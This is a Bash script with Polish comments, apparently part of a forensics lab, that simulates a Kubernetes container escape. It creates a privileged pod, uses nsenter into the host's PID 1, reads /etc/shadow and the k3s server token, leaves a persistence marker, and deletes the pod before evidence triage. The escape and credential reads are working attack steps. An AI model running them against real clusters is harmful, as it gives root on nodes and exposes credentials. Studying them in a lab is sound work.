#!/usr/bin/env bash
# Scenariusz 1: ucieczka z kontenera przez privileged pod (ATT&CK T1610, T1611).
# Uruchamiane na HOŚCIE (stacja analityka) z działającym kubectl do klastra labu.
#
# Przebieg:
#   setup   — (admin) namespace i konto atakującego z prawem do podów (attacker.yaml)
#   deploy  — (atakujący) tworzy uprzywilejowanego poda (pod.yaml)
#   escape  — z wnętrza poda wchodzi `nsenter` w przestrzenie nazw hosta (PID 1),
#             czyta pliki dostępne tylko rootowi na węźle i zostawia marker persystencji
#   delete  — (atakujący) usuwa poda, żeby zatrzeć ślady; potem drugi triage
#   clean   — (admin) usuwa namespace i marker z węzłów (UWAGA: dopiero po obu triage!)
# Bez argumentu: setup + deploy + escape.
#
# Scenariusz uruchamiamy dwa razy: w fazie A (make phase-a) i w fazie B (make phase-b),
# za każdym razem porównując, jakie ślady zostają. Zebranie dowodów: make triage.
# shellcheck source=scenarios/lib.sh
source "$(dirname "$0")/../lib.sh"

NS=${NS:-dev}
POD=${POD:-privesc}
DIR=$(cd "$(dirname "$0")" && pwd)
SA=ci-deployer
MARKER="/krycy-pwned-scenariusz1"

# Marker z poprzedniego przebiegu udawałby dowód z bieżącego (np. z fazy A w fazie B)
require_no_marker() {
  local n state
  for n in $(all_nodes); do
    state=$(node_out "$n" sh -c "if [ -e $MARKER ]; then echo jest; else echo brak; fi")
    [ "$state" = brak ] || die "na węźle $n jest marker z poprzedniego przebiegu; najpierw: $0 clean"
  done
}

setup() {
  require_no_marker
  log "scenariusz 1: (admin) namespace $NS i konto atakującego $SA"
  kubectl create namespace "$NS" --dry-run=client -o yaml | kubectl apply -f -
  kubectl apply -n "$NS" -f "$DIR/attacker.yaml"
}

deploy() {
  attacker_login "$NS" "$SA"
  log "scenariusz 1: (atakujący) tworzę uprzywilejowanego poda $POD"
  as_attacker apply -n "$NS" -f "$DIR/pod.yaml"
  as_attacker wait -n "$NS" --for=condition=Ready "pod/$POD" --timeout=120s
  node=$(as_attacker get pod -n "$NS" "$POD" -o jsonpath='{.spec.nodeName}')
  log "pod $POD działa na węźle: $node"
}

# Polecenia wykonywane JUŻ NA HOŚCIE (po przeskoczeniu z kontenera).
# nsenter przejmuje przestrzenie nazw procesu 1 (hosta): mnt, uts, ipc, net, pid.
# shellcheck disable=SC2016  # $(date) ma się wykonać na węźle, nie tutaj
host_cmds='
echo "== jesteśmy na hoście =="
hostname
id
echo "--- /etc/machine-id (tożsamość węzła) ---"; cat /etc/machine-id 2>/dev/null
echo "--- pierwsza linia /etc/shadow (dowód roota na hoście) ---"; head -n1 /etc/shadow 2>/dev/null
echo "--- token k3s (jeśli to węzeł-serwer) ---"; cat /var/lib/rancher/k3s/server/token 2>/dev/null || echo "(brak: to węzeł-agent)"
echo "--- persystencja: zostawiam marker '"$MARKER"' ---"; echo "krycy $(date -u +%FT%TZ)" > '"$MARKER"'; ls -l '"$MARKER"'
'

escape() {
  attacker_login "$NS" "$SA"
  log "scenariusz 1: ucieczka z kontenera przez nsenter (proces 1 hosta)"
  # busybox ma applet nsenter; hostPID daje widoczność PID 1, privileged daje uprawnienia
  as_attacker exec -n "$NS" "$POD" -- \
    nsenter --target 1 --mount --uts --ipc --net --pid -- sh -c "$host_cmds"
  log "gotowe. Teraz: make triage NS=$NS POD=$POD, potem $0 delete i drugi triage"
}

delete_pod() {
  attacker_login "$NS" "$SA"
  log "scenariusz 1: (atakujący) usuwam poda $POD, zacieram ślady"
  as_attacker delete pod -n "$NS" "$POD" --timeout=120s
  after_delete "$NS" "$POD"
}

clean() {
  local n
  warn "usuwam namespace $NS i marker z węzłów — rób to DOPIERO po obu triage (dowody przepadną)"
  kubectl delete namespace "$NS" --ignore-not-found --wait=false
  for n in $(all_nodes); do node_exec "$n" rm -f "$MARKER" </dev/null; done
}

case ${1:-all} in
  setup)  setup ;;
  deploy) deploy ;;
  escape) escape ;;
  delete) delete_pod ;;
  clean)  clean ;;
  all)    setup; deploy; escape ;;
  *) echo "Użycie: $0 [setup|deploy|escape|delete|clean]" >&2; exit 2 ;;
esac
